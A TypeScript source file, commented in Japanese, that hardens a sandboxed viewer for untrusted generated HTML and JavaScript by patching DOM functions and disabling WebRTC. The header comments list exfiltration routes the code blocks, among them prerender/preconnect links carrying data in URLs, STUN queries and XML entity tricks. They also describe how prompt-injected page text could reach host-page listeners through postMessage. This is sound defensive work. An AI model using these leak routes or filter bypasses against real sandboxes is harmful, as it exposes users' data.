// 生成物（信頼できない HTML・JavaScript）が、リソースヒントや WebRTC で、外のサーバーへ通信するのを防ぐ（#4）。
//
// サンドボックスの CSP（default-src 'none'）は、読み込み（fetch・img・script・style・font・media・frame・form・
// ping・beacon・WebSocket など）を止める。しかし、次は、対象外で、実 Chromium で、外のサーバーへ届くことを確かめた
// （e2e/hints.mjs）。URL・ホスト名に、ページ由来のデータを載せて、外へ出せる:
//   - <link rel="prerender" href="https://…?d=データ">  … 接続に加え、パス・クエリつきの要求そのものが届く
//   - <link rel="preconnect" href="https://データ.example.com"> … ホスト名の解決と接続（要求は、送られない）
//   - new RTCPeerConnection({ iceServers: [{ urls: "stun:データ.example.com" }] }) … STUN の問い合わせ（UDP）
// （prefetch・modulepreload・preload・stylesheet・Speculation Rules・img・CSS の url・@import などは、CSP で止まる。）
//
// 対策（どれも、生成物のスクリプトが動く前に、この window の中に入れる）:
//   1. <link> を、足される前に、塞ぐ。<link> は、要らない（生成物は、外部ファイルを使えない。プロンプトも、そう指示している）。
//      フレームを作る要素（iframe など。#84）も、同じ経路で、同じように塞ぐ（下の「これらが効くのは」）。
//      - 生成物の HTML から、すべて取り除く（stripLinkTags。文字列だけの処理で、linkFilter.ts に分けた。#51）。rel の値では選ばないので、rel="pre&#99;onnect" のような
//        文字参照や、大文字・小文字の違いでは、すり抜けられない。
//      - スクリプトが作る経路も、塞ぐ（guardLinkSinks）: createElement・createElementNS・innerHTML・outerHTML・
//        insertAdjacentHTML・document.write・DOMParser・createContextualFragment・setHTMLUnsafe・appendHTMLUnsafe など。
//        名前に HTML を含むメソッドは、知っているものは <link> を取り除いて通し、知らないもの（新しい API）と、
//        WritableStream で書き込むもの（streamHTMLUnsafe など）は、使えなくする（#4。Chromium 159 で、
//        appendHTMLUnsafe・beforeHTMLUnsafe・streamAppendHTMLUnsafe が、塞がれずに通った）。
//        XML の解析（DOMParser の XML の型・createDocument の link・XSLT）も、使えなくする（XML では、実体参照
//        &#60;link で、文字列の検査をすり抜けられる）。
//        足された後に外す方法は、間に合わない（prerender の要求は、足された瞬間に出る）ので、使わない。
//   2. RTCPeerConnection を、使えなくする（disableWebRtc）。
//   3. kit.ts が、<meta http-equiv="x-dns-prefetch-control" content="off"> を、生成物より前に書く前置きに入れる
//      （ページ内の DNS の先読みを止める。効果は、未検証）。
//   4. 文書を開き直す操作（document.open・document.close と、閉じた後の document.write）を、生成物に使わせない（#47）。
//      document.open() は、HTML の仕様どおり、文書の中身と、文書・window のイベントリスナーを、すべて消す（Blink では、
//      前置きの meta の効果も失われうる）。生成物のスクリプトが、document.open() の後に、自分の <meta> や <a href> を書くと、
//      3 の DNS の先読みの抑止も、viewer が登録したリンクの阻止（click リスナー）も、なくなった。閉じた文書（document.close()
//      の後）への document.write() も、暗黙に document.open() を呼ぶので、同じ。viewer 自身は、読み込み時に保持した
//      関数（natives.ts）を使うので、影響しない。document.write は、viewer の docWrite の同期実行中だけ
//      使える（生成物の <script> が、書き込みの途中で実行されて、自分の続きを書くのは、そのまま使える）。
//
// 守りの処理そのものを、生成物に、迂回させない（#4・#40。実 Chromium で、変更前のビルドで、次のどれもが通った）:
//   - 組み込みの差し替え（Function.prototype.call で、元の setter を盗む、String.prototype.indexOf・toLowerCase、
//     RegExp.prototype.test）: 組み込みは、読み込み時に取り出したもの（primordials.ts）を、プロパティを引かずに呼ぶ。
//     元の関数は、Reflect.apply（読み込み時のもの）で呼ぶ。
//   - 値の二度読み（toString が、1 回目は "span"、2 回目は "link" を返す）: ToString は、1 回だけ行い、
//     調べた文字列を、そのまま渡す。オプションのオブジェクト（customElements.define の extends）も、1 回だけ読み、
//     作り直して渡す。
//   - 取り除いた後に、つながってできる <link>（<<link>link …>。#40）: 下の「<link> の取り除き」。
//
// これらが効くのは、生成物が、この window の中でしか動けないため。新しい window（別の実行環境）を作る経路
// （about:blank・srcdoc・javascript:・data: の iframe、frame、object、embed、fencedframe、portal）は、CSP に頼らず、
// 要素そのものを作らせないことで塞ぐ（#84。<link> と同じ扱い。linkFilter.ts の「塞ぐ要素」と、下の createElement など）。
// 以前は「CSP の frame-src で止まることを、実 Chromium で確かめた」としていたが、その検査（e2e/hints.mjs）は、
// viewer の側から子の window を読むだけで、子が cross-origin（sandbox で、不透明なオリジン）だと、読み込まれたかに
// 関係なく合格していた。srcdoc の文書は、通信なしで作られるので、frame-src の対象外と考えられ（仕様の読み）、
// その文書には、ここの守りが入らない。srcdoc の書き込みも、二重の備えとして、使えなくする。
//
// 限界（残る経路）:
//   - 上の経路の、取りこぼし。DOM の、文字列を DOM にする経路は多く、新しい API が足されると、塞げていない口が増えうる
//     （名前に HTML を含まない、新しい API など）。同じ Realm で動く限り、組み込みの差し替えへの備えも、完全ではない。
//   - 次は、確かめられていない（効果・有無が、不明）: ページ内の <a href> による、ブラウザの DNS の先読み
//     （x-dns-prefetch-control で止まる想定）。
//   - ホストページと、その中のフレームへの postMessage（#86。受け入れた危険）: 生成物のスクリプトは、sandbox の中でも、
//     window.top.postMessage(…, "*")・top.frames[i].postMessage(…) で、ホストページと、その中のすべてのフレーム
//     （決済・認証・チャットの iframe など）へ、任意のメッセージを送れる（origin は "null"）。sandbox も CSP も、
//     postMessage を制限せず、window.top は書き換えられない（[LegacyUnforgeable]）ので、viewer の中からは塞げない。
//     送信元の確かめが甘いリスナーは多いので、ページの文（プロンプトインジェクション）が、PageViz を介して、
//     スクリプトとしてリスナーに届きうる。根本の対策は、表示の場所を変える（拡張機能の最上位の画面＝サイドパネル・
//     別タブで表示し、top をホストページにしない）か、スクリプトを動かさない表示（下）で、設計の判断になる（未決定）。
//   - 完全に塞ぐには、生成物の JavaScript を、実行させない（iframe の sandbox から allow-scripts を外す、
//     CSP の script-src から 'unsafe-inline' を外す など）しかない。そのとき、生成物は、静的な図・表だけになる
//     （インタラクションを使えなくなる）。判断は、利用者に委ねる。
//
// このファイルは、DOM の組み込みの関数を、置き換える。置き換える前の関数は、ここで取り出して保持し、
// viewer 自身は、natives.ts の関数（置き換える前に、保持したもの）を使う。

// lint の例外（このファイルだけ）:
//  - unbound-method: プロトタイプのアクセサ・メソッドを、取り出して、置き換える（this は、置き換えの中で、Reflect.apply で渡す）。
/* oxlint-disable typescript/unbound-method */

import { createLinkFilter, isBlockedTagName, stripLinkTags, type LinkFilter } from "./linkFilter";
import { domException, equalsAsciiIgnoreCase, getterOf, reflectApply, stringCharCodeAt, toText } from "./primordials";

// 値を、1 回だけ文字列にして、<link> を取り除く（toString が、呼ぶたびに違う値を返しても、調べた文字列を渡す）。
const stripValue = (value: unknown): string => stripLinkTags(toText(value));
// 書き込み（innerHTML など）の値。null は、そのまま（innerHTML = null は、空にする、という意味）。
const stripSetterValue = (value: unknown): unknown => (value === null ? null : stripValue(value));

// 文書に書き込むとき、書き込み元ごとに、別の流れ（フィルター）で扱う（上の、書き込みをまたぐ <link>）。
//  - viewer 自身の書き込み（filterWrite）
//  - 生成物の document.write・writeln（文書ごとに保留分を分ける。#245）
// 共有すると、生成物が document.write("<lin") と書いたとき、保留した分が、後の viewer の書き込みの先頭に、
// 巻き込まれた（#50）。保留した分は、まだ文書に書かれていないので、元の流れの続きの書き込みとだけ、つなげる。
// 文書を開き直すとき（viewer/index.ts）に、resetWrites する。
const writeFilter = createLinkFilter();
const NativeWeakMap = WeakMap;
let scriptWriteFilters = new NativeWeakMap<Document, LinkFilter>();
const { get: getFilter, set: setFilter } = scriptWriteFilters;

function scriptWriteFilter(doc: Document): LinkFilter {
  const existing = reflectApply(getFilter, scriptWriteFilters, [doc]);
  if (existing) return existing;
  const filter = createLinkFilter();
  reflectApply(setFilter, scriptWriteFilters, [doc, filter]);
  return filter;
}

/** 文書へ書き込む文字列から、<link> を取り除く（書き込みをまたぐ分を含む）。 */
export const filterWrite = (html: string): string => writeFilter.push(html);
/** 文書を開き直すときに呼ぶ（保留中の分を捨てる）。 */
export const resetWrites = (): void => {
  writeFilter.reset();
  scriptWriteFilters = new NativeWeakMap();
};

// 逐次表示で次の書き込みを待つ間も、暗黙の document.open() を防ぐ（#209）。
let documentWritable = false;
/** viewer の docWrite の直前に true、finally で false にする。 */
export const setDocumentWritable = (writable: boolean): void => {
  documentWritable = writable;
};

type AnyFunction = (this: unknown, ...args: unknown[]) => unknown;
const NS_HTML = "http://www.w3.org/1999/xhtml";

// 名前空間の引数（null・undefined は null。ほかは、1 回だけ文字列にする）。
const namespaceOf = (value: unknown): string | null => (value === null || value === undefined ? null : toText(value));

// 変更できない形で、プロトタイプの関数を、置き換える（読み込み時だけ呼ぶ）。
function replaceMethod(proto: object | undefined, name: string, make: (original: AnyFunction) => AnyFunction): void {
  if (!proto) return;
  const descriptor = Object.getOwnPropertyDescriptor(proto, name);
  if (!descriptor || typeof descriptor.value !== "function") return;
  try {
    Object.defineProperty(proto, name, {
      value: make(descriptor.value as AnyFunction),
      writable: false,
      configurable: false,
      enumerable: descriptor.enumerable ?? false,
    });
  } catch {
    // すでに変更できない場合など。そのままにする
  }
}

// 変更できない形で、プロトタイプのアクセサの、書き込みだけを、置き換える（読み込み時だけ呼ぶ）。
function replaceSetter(proto: object | undefined, name: string, make: (original: AnyFunction) => AnyFunction): void {
  if (!proto) return;
  const descriptor = Object.getOwnPropertyDescriptor(proto, name);
  if (!descriptor?.set) return;
  try {
    Object.defineProperty(proto, name, {
      get: descriptor.get,
      set: make(descriptor.set as AnyFunction),
      configurable: false,
      enumerable: descriptor.enumerable ?? false,
    });
  } catch {
    // そのままにする
  }
}

// 引数の index 番目（HTML の文字列）から、<link> を取り除いて、元の関数を呼ぶ。
// 引数の配列（残余引数。自分の要素だけを持つ）は、渡された範囲だけを書き換える（範囲の外に書くと、
// Array.prototype の、生成物が足した setter・getter を、通りうる）。
const withStrippedArgument = (original: AnyFunction, index: number): AnyFunction =>
  function (this: unknown, ...args: unknown[]) {
    if (index < args.length) args[index] = stripValue(args[index]);
    return reflectApply(original, this, args);
  };

// 使えなくした関数。呼ぶと、例外にする。
const disabled = (name: string): AnyFunction =>
  function () {
    throw domException(`${name} は、使えません。`, "NotSupportedError");
  };

// 名前に HTML を含むメソッドのうち、HTML の文字列を受け取るもの（名前 → 引数の位置）。
// ここにない名前（新しい API）は、使えなくする。stream で始まるもの（WritableStream で書き込む）も、使えなくする。
const HTML_ARGUMENT_INDEX: Readonly<Record<string, number>> = {
  insertAdjacentHTML: 1,
  setHTML: 0,
  setHTMLUnsafe: 0,
  afterHTML: 0,
  afterHTMLUnsafe: 0,
  appendHTML: 0,
  appendHTMLUnsafe: 0,
  beforeHTML: 0,
  beforeHTMLUnsafe: 0,
  prependHTML: 0,
  prependHTMLUnsafe: 0,
  replaceWithHTML: 0,
  replaceWithHTMLUnsafe: 0,
  parseHTML: 0,
  parseHTMLUnsafe: 0,
};
// 名前に HTML を含むが、HTML の文字列から DOM を作らないもの（そのまま）。
const PATCH_METHODS = new Set(["patchSelf", "patchAll", "patchBefore", "patchAfter", "patchBetween"]);
const HTML_NAMES_WITHOUT_PARSING = new Set(["getHTML", "createHTMLDocument"]);

// 対象（プロトタイプ・コンストラクター）の、名前に HTML を含むメソッドと、書き込みのアクセサを、塞ぐ。
function guardHtmlNamedMembers(target: object | undefined): void {
  if (!target) return;
  for (const name of Object.getOwnPropertyNames(target)) {
    if (PATCH_METHODS.has(name)) {
      replaceMethod(target, name, () => disabled(name));
      continue;
    }
    if (!name.includes("HTML") || HTML_NAMES_WITHOUT_PARSING.has(name)) continue;
    const descriptor = Object.getOwnPropertyDescriptor(target, name);
    if (!descriptor) continue;
    if (typeof descriptor.value === "function") {
      const index = Object.hasOwn(HTML_ARGUMENT_INDEX, name) ? HTML_ARGUMENT_INDEX[name] : undefined;
      replaceMethod(target, name, (original) =>
        index === undefined || name.startsWith("stream") ? disabled(name) : withStrippedArgument(original, index));
    } else if (descriptor.set) {
      // innerHTML・outerHTML（書き込み）
      replaceSetter(target, name, (original) =>
        function (this: unknown, value: unknown) {
          reflectApply(original, this, [stripSetterValue(value)]);
        });
    }
  }
}

// 名前で、使えなくする（グローバルの、コンストラクターなど。後から、生成物が、復元できないよう、変更不可にする）。
function removeGlobals(view: Window, names: readonly string[]): void {
  for (const name of names) {
    try {
      Object.defineProperty(view, name, { value: undefined, writable: false, configurable: false });
    } catch {
      // すでに変更不可の場合など。そのままにする
    }
  }
}

function guardElementCreation(view: Window & typeof globalThis): void {
  // ---- 作る経路 ----
  replaceMethod(view.Document?.prototype, "createElement", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 0) {
        const tag = toText(args[0]);
        args[0] = isBlockedTagName(tag) ? "span" : tag;
      }
      return reflectApply(original, this, args);
    });
  replaceMethod(view.Document?.prototype, "createElementNS", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 1) {
        const namespace = namespaceOf(args[0]);
        const name = toText(args[1]);
        args[0] = namespace;
        args[1] = namespace === NS_HTML && isBlockedTagName(name) ? "span" : name;
      }
      return reflectApply(original, this, args);
    });
  // XML の文書を、名前を指定して作る（文書の要素が、XHTML の link になる）
  replaceMethod(view.DOMImplementation?.prototype, "createDocument", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 1) {
        const namespace = namespaceOf(args[0]);
        const name = args[1] === null ? "" : toText(args[1]);
        args[0] = namespace;
        args[1] = namespace === NS_HTML && isBlockedTagName(name) ? "span" : name;
      }
      return reflectApply(original, this, args);
    });
  // 組み込みの要素を拡張する形（customElements.define(…, { extends: "link" })）で、<link> を作る経路。
  // オプションは、1 回だけ読み、作り直して渡す（getter が、2 回目に link を返す、二度読みを防ぐ。
  // extends は、自分のプロパティとして持たせ、Object.prototype の、生成物が足した getter を通らない）。
  replaceMethod(view.CustomElementRegistry?.prototype, "define", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 2) {
        const options = args[2];
        if ((typeof options === "object" && options !== null) || typeof options === "function") {
          const raw = (options as { extends?: unknown }).extends;
          const extended = raw === undefined ? undefined : toText(raw);
          if (extended !== undefined && isBlockedTagName(extended)) throw domException(`${extended} は、拡張できません。`, "NotSupportedError");
          args[2] = { extends: extended };
        }
      }
      return reflectApply(original, this, args);
    });
}

function guardHtmlParsingSinks(view: Window & typeof globalThis): void {
  // ---- 文字列から作る経路 ----
  // 名前に HTML を含むもの（innerHTML・outerHTML・insertAdjacentHTML・setHTMLUnsafe・appendHTMLUnsafe・
  // Document.parseHTMLUnsafe など。知らないもの・stream で始まるものは、使えなくする）
  // HTMLDocument と Document が同じプロトタイプを共有する場合は一度だけ処理する。
  for (const target of new Set([
    view.Element?.prototype,
    view.CharacterData?.prototype,
    view.DocumentType?.prototype,
    view.Text?.prototype,
    view.Comment?.prototype,
    view.CDATASection?.prototype,
    view.ProcessingInstruction?.prototype,
    view.HTMLDocument?.prototype,
    view.XMLDocument?.prototype,
    view.ShadowRoot?.prototype,
    view.Document?.prototype,
    view.Document,
    view.DocumentFragment?.prototype,
    view.Node?.prototype,
    view.HTMLElement?.prototype,
    view.HTMLTemplateElement?.prototype,
    view.Range?.prototype,
    view.DOMImplementation?.prototype,
  ])) {
    guardHtmlNamedMembers(target);
  }
  replaceMethod(view.Range?.prototype, "createContextualFragment", (original) => withStrippedArgument(original, 0));
  // DOMParser: HTML だけを許す。XML の型（text/xml・application/xml・application/xhtml+xml・image/svg+xml）は、
  // 使えなくする（XML では、実体参照 <!ENTITY e "&#60;link …"> で、文字列の検査をすり抜けて、link を作れた）。
  replaceMethod(view.DOMParser?.prototype, "parseFromString", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length < 2) return reflectApply(original, this, args);
      const type = toText(args[1]);
      if (type !== "text/html") throw domException("HTML 以外の解析は、使えません。", "NotSupportedError");
      return reflectApply(original, this, [stripValue(args[0]), type]);
    });
  // execCommand("insertHTML", …, html)（編集可能な要素への、HTML の挿入）
  replaceMethod(view.Document?.prototype, "execCommand", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 0) {
        const command = toText(args[0]);
        args[0] = command;
        if (args.length > 2 && equalsAsciiIgnoreCase(command, 0, command.length, "inserthtml")) args[2] = stripValue(args[2]);
      }
      return reflectApply(original, this, args);
    });
}

function guardDocumentStreams(view: Window & typeof globalThis): void {
  // 文書を開き直す操作（上の 4）。open() は、引数なしでも、3 引数（window.open と同じ）でも、使えなくする。
  // viewer 自身は、読み込み時に保持した関数（natives.ts）を使う。
  for (const name of ["open", "close"]) {
    replaceMethod(view.Document?.prototype, name, () => disabled(`document.${name}`));
  }
  // パーサーを途中で止めさせない。stop の定義場所は環境によって異なる（#209）。
  replaceMethod(view, "stop", () => disabled("window.stop"));
  replaceMethod(view.Window?.prototype, "stop", () => disabled("window.stop"));
  const readyStateOf = view.Document && getterOf(view.Document.prototype, "readyState");

  // 生成物が、自分で、document.write・writeln を呼ぶ経路。viewer 自身の書き込みとは別の流れ（scriptWriteFilter）で扱う
  // （viewer 自身は、置き換える前の関数を使い、取り除きは、filterWrite で、自分で行う）。
  // 文書が閉じた後は、使えなくする（暗黙の document.open() で、文書とリスナーが消えるため。上の 4）。
  // writeln は、仕様どおり引数の末尾に "\n" を付けてからフィルターへ渡し、差し替え前の write を呼ぶ（#109）。
  // フィルターの後ろで元の writeln を呼ぶと、行末が未完結のタグ名（"<div"・"<li" など）のとき、
  // 保留中のタグ名より先に "\n" だけが出力され、次の書き込みと直結して HTML が壊れるため。
  let nativeWrite: AnyFunction | undefined;
  const makeWriteWrapper = (name: "write" | "writeln", target: AnyFunction, suffix: string): AnyFunction =>
    function (this: unknown, ...texts: unknown[]) {
      const doc = view.document;
      if (!documentWritable || this !== doc || readyStateOf?.(this) !== "loading") {
        throw domException(`document.${name} は、viewer が文書に書き込む間だけ使えます。`, "InvalidStateError");
      }
      let joined = "";
      for (let i = 0; i < texts.length; i += 1) joined += toText(texts[i]);
      return reflectApply(target, this, [scriptWriteFilter(doc).push(joined + suffix)]);
    };
  replaceMethod(view.Document?.prototype, "write", (original) => {
    nativeWrite = original;
    return makeWriteWrapper("write", original, "");
  });
  replaceMethod(view.Document?.prototype, "writeln", () =>
    nativeWrite ? makeWriteWrapper("writeln", nativeWrite, "\n") : disabled("document.writeln"));
}

function guardSrcdocAttributes(view: Window & typeof globalThis): void {
  // srcdoc（#84）。フレームを作る要素は、上の経路で、すべて塞いでいるので、srcdoc を持つ要素は、生成物には作れない
  // はずだが、取りこぼし（新しい API など）に備えて、srcdoc の書き込みも、使えなくする（二重の備え）。
  // 属性のノード（createAttribute・setAttributeNode・Attr の value）の経路は、塞いでいない（要素を作れないことに頼る）。
  replaceSetter(view.HTMLIFrameElement?.prototype, "srcdoc", () => disabled("srcdoc"));
  replaceMethod(view.Element?.prototype, "setAttribute", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 0) {
        const name = toText(args[0]);
        args[0] = name;
        if (equalsAsciiIgnoreCase(name, 0, name.length, "srcdoc")) throw domException("srcdoc は、使えません。", "NotSupportedError");
      }
      return reflectApply(original, this, args);
    });
  replaceMethod(view.Element?.prototype, "setAttributeNS", (original) =>
    function (this: unknown, ...args: unknown[]) {
      if (args.length > 1) {
        args[0] = namespaceOf(args[0]);
        const name = toText(args[1]);
        args[1] = name;
        // 修飾名（接頭辞:名前）の、接頭辞を除いた名前
        let local = 0;
        for (let i = name.length - 1; i >= 0; i -= 1) {
          if (stringCharCodeAt(name, i) === 58) {
            local = i + 1;
            break;
          }
        }
        if (equalsAsciiIgnoreCase(name, local, name.length, "srcdoc")) throw domException("srcdoc は、使えません。", "NotSupportedError");
      }
      return reflectApply(original, this, args);
    });
}

/**
 * スクリプトが、<link> を作る・文字列から作る経路を、塞ぐ。
 * 作る経路（createElement など）は、<link> の代わりに、何もしない要素（span）を返す。
 * 文字列から作る経路（innerHTML など）は、文字列から <link> を取り除いて、渡す。
 */
export function guardLinkSinks(view: Window & typeof globalThis): void {
  guardElementCreation(view);
  guardHtmlParsingSinks(view);
  guardDocumentStreams(view);
  guardSrcdocAttributes(view);
  // XSLT（変換の結果として、任意の要素を作れる）。この Chromium には、ない（あれば、使えなくする）
  removeGlobals(view, ["XSLTProcessor"]);
}

// このウィンドウで、ICE（STUN・TURN の問い合わせ）を始められる、コンストラクター。
const WEBRTC_CONSTRUCTORS = ["RTCPeerConnection", "webkitRTCPeerConnection"];

/** RTCPeerConnection を、使えなくする（後から、生成物が、復元できないよう、変更不可にする）。 */
export function disableWebRtc(view: Window): void {
  removeGlobals(view, WEBRTC_CONSTRUCTORS);
}
